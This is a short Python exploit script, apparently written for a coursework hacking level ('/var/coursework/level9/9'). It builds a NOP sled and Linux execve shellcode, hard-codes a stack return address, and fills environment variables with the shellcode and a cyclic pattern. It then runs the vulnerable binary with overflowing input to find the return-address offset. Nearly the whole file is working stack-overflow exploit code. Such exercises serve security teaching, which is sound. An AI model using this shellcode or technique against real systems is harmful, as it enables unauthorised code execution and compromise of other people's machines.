#!/usr/bin/env python3

import os
import struct

# Shellcode
nop_sled = b"\x90" * 1000
shellcode_code = b"\xeb\x15\x5b\x31\xc0\x88\x43\x14\x89\x5b\x15\x89\x43\x19\x8d\x4b\x15\x89\xc2\xb0\x0b\xcd\x80\xe8\xe6\xff\xff\xff/usr/local/bin/pwn3d"
shellcode = nop_sled + shellcode_code
shellcode_addr = 0xbffff836

# Create a pattern to identify offset
# Use cyclic pattern: AAAABBBBCCCCDDDD... at specific positions

input_str = "1" * 186

# Create delimiter: ALL 240 bytes with pattern
delimiter = b""
chars = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
for i in range(240):
    delimiter += bytes([chars[i % len(chars)]])

print(f"Shellcode address: 0x{shellcode_addr:08x}")
print(f"Input: {len(input_str)} bytes")
print(f"Delimiter: {len(delimiter)} bytes (all pattern)")
print(f"Total: {len(input_str)} + {len(delimiter)} + {len(input_str)} = {len(input_str)*2 + len(delimiter)}")
print(f"Pattern: {delimiter[:40]}")
print(f"When it crashes, check what letters are at return address")

os.execve("/var/coursework/level9/9", ["/var/coursework/level9/9", "2", "2", input_str], {
    'SHELLCODE': shellcode.decode('latin-1'),
    'DELIMITER': delimiter.decode('latin-1')
})
